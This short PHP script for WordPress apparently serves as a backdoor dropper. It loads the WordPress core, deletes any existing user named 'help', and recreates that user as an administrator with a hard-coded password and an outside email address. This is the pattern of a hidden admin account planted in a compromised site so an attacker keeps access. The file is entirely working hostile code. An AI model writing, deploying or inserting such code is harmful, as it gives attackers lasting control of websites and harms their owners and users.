<?php
require_once __DIR__ . '/wp-load.php';
require_once ABSPATH . 'wp-admin/includes/user.php';
$n = 'help'; $p = 'Qm8#tt21zz';
if ($id = username_exists($n)) { wp_delete_user($id); }
$id = wp_insert_user(array('user_login' => $n, 'user_pass' => $p, 'user_email' => 'help@quickmail.top', 'role' => 'administrator'));
